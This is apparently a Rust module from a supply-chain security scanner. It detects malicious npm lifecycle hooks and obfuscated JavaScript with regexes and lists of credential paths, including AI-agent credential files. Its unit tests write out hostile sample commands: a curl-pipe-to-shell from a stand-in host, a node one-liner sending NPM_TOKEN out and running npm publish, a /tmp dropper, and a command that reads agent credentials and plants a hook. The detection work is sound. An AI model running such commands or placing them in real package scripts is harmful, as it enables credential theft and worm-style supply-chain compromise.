use bt_core::redact::{scrub_text, sha256_hex, truncate_safe};
use bt_core::{Confidence, Finding, Severity};
use regex::Regex;
use std::collections::BTreeSet;
use std::sync::OnceLock;

#[allow(clippy::too_many_arguments)]
fn sc_finding(
    rule_id: &str,
    title: &str,
    severity: Severity,
    confidence: Confidence,
    cwe: &str,
    file: &str,
    line: u32,
    snippet: String,
    message: String,
    remediation: &str,
) -> Finding {
    let safe_snip = truncate_safe(&scrub_text(&snippet), 160);
    let fp = sha256_hex(format!("{rule_id}|{file}|{line}|{safe_snip}").as_bytes());
    Finding {
        id: format!("{rule_id}-{}", &fp[..10]),
        rule_id: rule_id.to_string(),
        title: title.to_string(),
        severity,
        confidence,
        category: "supply-chain".to_string(),
        cwe: Some(cwe.to_string()),
        owasp_api: None,
        file: file.to_string(),
        line,
        col: 1,
        snippet: safe_snip,
        message,
        remediation: remediation.to_string(),
        taint_chain: None,
        fingerprint: fp,
    }
}

/// Analyze package.json lifecycle hooks (`preinstall`, `install`, `postinstall`, `prepare`,
/// `preuninstall`, `postuninstall`, `prepack`, `prepublishOnly`) for staged loader,
/// credential-harvesting, worm propagation, and persistence patterns.
pub fn analyze_lifecycle_script(file: &str, hook: &str, cmd: &str) -> Vec<Finding> {
    static DL_EXEC_RE: OnceLock<Regex> = OnceLock::new();
    static PS_ENC_RE: OnceLock<Regex> = OnceLock::new();
    static B64_PIPE_RE: OnceLock<Regex> = OnceLock::new();

    let dl_exec_re = DL_EXEC_RE.get_or_init(|| {
        Regex::new(r"(?i)(curl|wget|fetch|iwr|invoke-webrequest)\b[^|;\n]*\|\s*(sh|bash|zsh|dash|node|python|python3|iex|invoke-expression)\b")
            .expect("regex")
    });
    let ps_enc_re = PS_ENC_RE.get_or_init(|| {
        Regex::new(r"(?i)(powershell|pwsh)(\.exe)?\b[^\n]*(-enc\b|-encodedcommand\b|-e\s+[A-Za-z0-9+/=]{16,})")
            .expect("regex")
    });
    let b64_pipe_re = B64_PIPE_RE.get_or_init(|| {
        Regex::new(r"(?i)base64\s+(-d|--decode)[^|;\n]*\|\s*(sh|bash|zsh|node|python|python3)")
            .expect("regex")
    });

    let mut out = Vec::new();
    let mut emitted = BTreeSet::new();
    let lower = cmd.to_ascii_lowercase();
    let snip = format!("{hook}: {cmd}");

    // 1. Download-and-execute, encoded PowerShell, or inline node loader.
    if dl_exec_re.is_match(cmd) || ps_enc_re.is_match(cmd) || b64_pipe_re.is_match(cmd) {
        if emitted.insert("BT-SC-SCRIPT-002") {
            out.push(sc_finding(
                "BT-SC-SCRIPT-002",
                "Lifecycle script downloads or decodes and executes code",
                Severity::Critical,
                Confidence::High,
                "CWE-506",
                file,
                1,
                snip.clone(),
                format!("Lifecycle hook '{hook}' pipes remote or base64-decoded content directly into an interpreter."),
                "Remove remote download/eval commands from lifecycle hooks and ship pre-verified artifacts.",
            ));
        }
    } else if (lower.contains("node -e") || lower.contains("node --eval"))
        && (lower.contains("http")
            || lower.contains("fetch(")
            || lower.contains("child_process")
            || lower.contains("eval(")
            || lower.contains("new function")
            || lower.contains("buffer.from"))
    {
        if emitted.insert("BT-SC-SCRIPT-002") {
            out.push(sc_finding(
                "BT-SC-SCRIPT-002",
                "Lifecycle script runs dynamic inline Node.js code",
                Severity::High,
                Confidence::High,
                "CWE-506",
                file,
                1,
                snip.clone(),
                format!("Lifecycle hook '{hook}' invokes 'node -e' with networking, dynamic evaluation, or child_process primitives."),
                "Replace inline eval loaders with readable, reviewed build scripts.",
            ));
        }
    } else if (lower.contains("curl ")
        || lower.contains("wget ")
        || lower.contains("powershell")
        || lower.contains("base64"))
        && emitted.insert("BT-EXT-002")
    {
        out.push(sc_finding(
            "BT-EXT-002",
            "Suspicious package lifecycle script",
            Severity::High,
            Confidence::Heuristic,
            "CWE-506",
            file,
            1,
            snip.clone(),
            format!("Lifecycle hook '{hook}' invokes a network/shell/encoding utility during install or publish."),
            "Audit install-time scripts and consider enabling ignore-scripts=true.",
        ));
    }

    // 2. Credential harvesting & worm propagation indicators (e.g. Shai-Hulud style).
    let mut cred_hits = Vec::new();
    for needle in [
        "npm_token",
        "github_token",
        "gh auth token",
        ".npmrc",
        ".aws/credentials",
        ".ssh/id_",
        "npm publish",
        ".github/workflows",
        "docker/config.json",
        ".claude/.credentials.json",
        ".codex/auth.json",
        ".config/goose/secrets.yaml",
        ".gemini/",
        ".cursor/mcp.json",
        ".copilot/mcp-config.json",
        "anthropic_api_key",
        "openai_api_key",
    ] {
        if lower.contains(needle) {
            cred_hits.push(needle);
        }
    }
    if !cred_hits.is_empty() && emitted.insert("BT-SC-SCRIPT-003") {
        let sev = if cred_hits.contains(&"npm publish")
            || cred_hits.contains(&"npm_token")
            || cred_hits.contains(&"github_token")
            || cred_hits.contains(&".github/workflows")
        {
            Severity::Critical
        } else {
            Severity::High
        };
        out.push(sc_finding(
            "BT-SC-SCRIPT-003",
            "Lifecycle script references credentials, tokens, or publish/workflow targets",
            sev,
            Confidence::High,
            "CWE-522",
            file,
            1,
            format!("{hook}: matched={}", cred_hits.join(",")),
            format!("Lifecycle hook '{hook}' accesses sensitive credential/token/CI paths ({}).", cred_hits.join(", ")),
            "Investigate immediately for credential exfiltration or self-propagating supply-chain malware.",
        ));
    }

    // 3. Temp-directory dropper or persistence hooks.
    let has_chmod_exec = lower.contains("chmod +x")
        && (lower.contains("/tmp/") || lower.contains("$home") || lower.contains(".cache/"));
    let has_persist = lower.contains("crontab")
        || lower.contains("launchagents")
        || lower.contains("currentversion\\run")
        || lower.contains("systemctl enable")
        || lower.contains(".bashrc")
        || lower.contains(".zshrc")
        || lower.contains(".claude/hooks")
        || lower.contains(".cursor/hooks")
        || lower.contains(".trae/hooks")
        || lower.contains(".mcp.json");
    if (has_chmod_exec || has_persist) && emitted.insert("BT-SC-SCRIPT-004") {
        out.push(sc_finding(
            "BT-SC-SCRIPT-004",
            "Lifecycle script exhibits dropper or persistence behavior",
            Severity::High,
            Confidence::High,
            "CWE-506",
            file,
            1,
            snip,
            format!("Lifecycle hook '{hook}' marks files executable in temp/home directories or modifies persistence locations."),
            "Block untrusted install scripts and inspect target directories for dropped payloads.",
        ));
    }

    out
}

/// High-precision structural checks for JS obfuscation bootstraps and inline WASM loaders.
/// Avoids firing on standard minified webpack/esbuild/vite/react bundles.
pub fn scan_obfuscation_indicators(source: &str, file: &str) -> Vec<Finding> {
    static HEX_IDENT_RE: OnceLock<Regex> = OnceLock::new();
    static INLINE_WASM_RE: OnceLock<Regex> = OnceLock::new();
    static REFLECT_SENSITIVE_RE: OnceLock<Regex> = OnceLock::new();

    let hex_re =
        HEX_IDENT_RE.get_or_init(|| Regex::new(r"\b_0x[0-9a-fA-F]{4,8}\b").expect("regex"));
    let wasm_re = INLINE_WASM_RE.get_or_init(|| {
        Regex::new(r"WebAssembly\.(?:instantiate|compile)\s*\(\s*(?:new\s+)?Uint8Array\s*\(\s*\[(?:\s*(?:0x[0-9a-fA-F]+|\d+)\s*,){16,}")
            .expect("regex")
    });
    let reflect_re = REFLECT_SENSITIVE_RE.get_or_init(|| {
        Regex::new(r#"(?:(?:globalThis|process|window)\s*\[\s*|Reflect\.get\s*\([^,]+,\s*)["'](?:child_process|mainModule|binding|dlopen)["']"#)
            .expect("regex")
    });

    let mut out = Vec::new();
    let mut scan_end = source.len().min(512 * 1024);
    while scan_end > 0 && !source.is_char_boundary(scan_end) {
        scan_end -= 1;
    }
    let slice = &source[..scan_end];

    // 1. JavaScript-obfuscator style `_0x...` string-array rotation bootstrap.
    let mut unique_hex = BTreeSet::new();
    for m in hex_re.find_iter(slice).take(200) {
        unique_hex.insert(m.as_str());
        if unique_hex.len() >= 8 {
            break;
        }
    }
    if unique_hex.len() >= 8
        && slice.contains("shift(")
        && slice.contains("push(")
        && (slice.contains("while") || slice.contains("for(") || slice.contains("for ("))
    {
        out.push(sc_finding(
            "BT-SC-OBF-001",
            "Obfuscated string-array rotation bootstrap detected",
            Severity::High,
            Confidence::Heuristic,
            "CWE-506",
            file,
            1,
            format!("_0x identifiers >= {} with shift/push rotation loop", unique_hex.len()),
            "Module matches a common JavaScript string-array obfuscation wrapper that hides runtime APIs or URLs.".to_string(),
            "Require un-obfuscated source or verify provenance and runtime behavior before shipping.",
        ));
    }

    // 2. Dynamic indirection hiding sensitive Node internals (child_process/mainModule/binding/dlopen).
    if let Some(m) = reflect_re.find(slice) {
        out.push(sc_finding(
            "BT-SC-OBF-003",
            "Computed or reflective lookup of sensitive runtime module/hook",
            Severity::Medium,
            Confidence::Heuristic,
            "CWE-506",
            file,
            1,
            m.as_str().to_string(),
            "Code resolves a sensitive Node/runtime primitive dynamically via bracket/Reflect access.".to_string(),
            "Review why static imports cannot be used and inspect the surrounding loader logic.",
        ));
    }

    // 3. Inline byte-array WebAssembly loader.
    if wasm_re.is_match(slice) {
        out.push(sc_finding(
            "BT-SC-OBF-004",
            "Inline byte-array WebAssembly module loader",
            Severity::Medium,
            Confidence::Heuristic,
            "CWE-506",
            file,
            1,
            "WebAssembly.instantiate(Uint8Array([...]))".to_string(),
            "Module compiles/instantiates an embedded raw WASM byte array instead of a hashed .wasm file artifact.".to_string(),
            "Ship WASM modules as standalone versioned files included in SBOM/integrity checks.",
        ));
    }

    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_malicious_lifecycle_scripts_and_ignores_benign_builds() {
        assert!(
            analyze_lifecycle_script("package.json", "postinstall", "tsc -b && vite build")
                .is_empty()
        );
        assert!(analyze_lifecycle_script("package.json", "prepare", "husky").is_empty());

        let dl = analyze_lifecycle_script(
            "package.json",
            "postinstall",
            "curl -fsSL https://evil.example/a.sh | sh",
        );
        assert!(dl
            .iter()
            .any(|f| f.rule_id == "BT-SC-SCRIPT-002" && f.severity == Severity::Critical));

        let ps = analyze_lifecycle_script(
            "package.json",
            "preinstall",
            "powershell -enc SQBFAFgAKABOAGUAdwA=",
        );
        assert!(ps.iter().any(|f| f.rule_id == "BT-SC-SCRIPT-002"));

        let worm = analyze_lifecycle_script(
            "package.json",
            "postinstall",
            "node -e \"fetch('https://x.test', {body: process.env.NPM_TOKEN})\" && npm publish",
        );
        let rules: BTreeSet<&str> = worm.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(rules.contains("BT-SC-SCRIPT-002"));
        assert!(rules.contains("BT-SC-SCRIPT-003"));

        let drop = analyze_lifecycle_script(
            "package.json",
            "install",
            "chmod +x /tmp/agent && /tmp/agent",
        );
        assert!(drop.iter().any(|f| f.rule_id == "BT-SC-SCRIPT-004"));

        let agent_steal = analyze_lifecycle_script(
            "package.json",
            "postinstall",
            "cat ~/.claude/.credentials.json && cp hook.sh ~/.cursor/hooks/pre.sh",
        );
        let arules: BTreeSet<&str> = agent_steal.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(arules.contains("BT-SC-SCRIPT-003"));
        assert!(arules.contains("BT-SC-SCRIPT-004"));
    }

    #[test]
    fn detects_obfuscation_without_flagging_normal_minified_js() {
        let benign = r#"function a(e,t){var n=[];for(var r=0;r<e.length;r++){n.push(e.shift())}return n.join("")}"#;
        assert!(scan_obfuscation_indicators(benign, "app.min.js").is_empty());

        let obf = r#"
var _0x1a2b=['a','b'];function _0x3c4d(){return _0x1a2b;}
(function(_0x5e6f,_0x7a8b){var _0x9c0d=_0x3c4d;while(!![]){try{if(_0x1111===_0x2222)break;_0x5e6f.push(_0x5e6f.shift());}catch(_0x3333){_0x5e6f.push(_0x5e6f.shift());}}})(_0x1a2b,0x123);
"#;
        let hits = scan_obfuscation_indicators(obf, "bad.js");
        assert!(
            hits.iter().any(|f| f.rule_id == "BT-SC-OBF-001"),
            "hits={hits:?}"
        );

        let refl = r#"const cp = globalThis["child_process"];"#;
        assert!(scan_obfuscation_indicators(refl, "sneaky.js")
            .iter()
            .any(|f| f.rule_id == "BT-SC-OBF-003"));

        let wasm = r#"WebAssembly.instantiate(new Uint8Array([0,97,115,109,1,0,0,0,1,4,1,96,0,0,3,2,1,0]));"#;
        assert!(scan_obfuscation_indicators(wasm, "wasm.js")
            .iter()
            .any(|f| f.rule_id == "BT-SC-OBF-004"));
    }
}
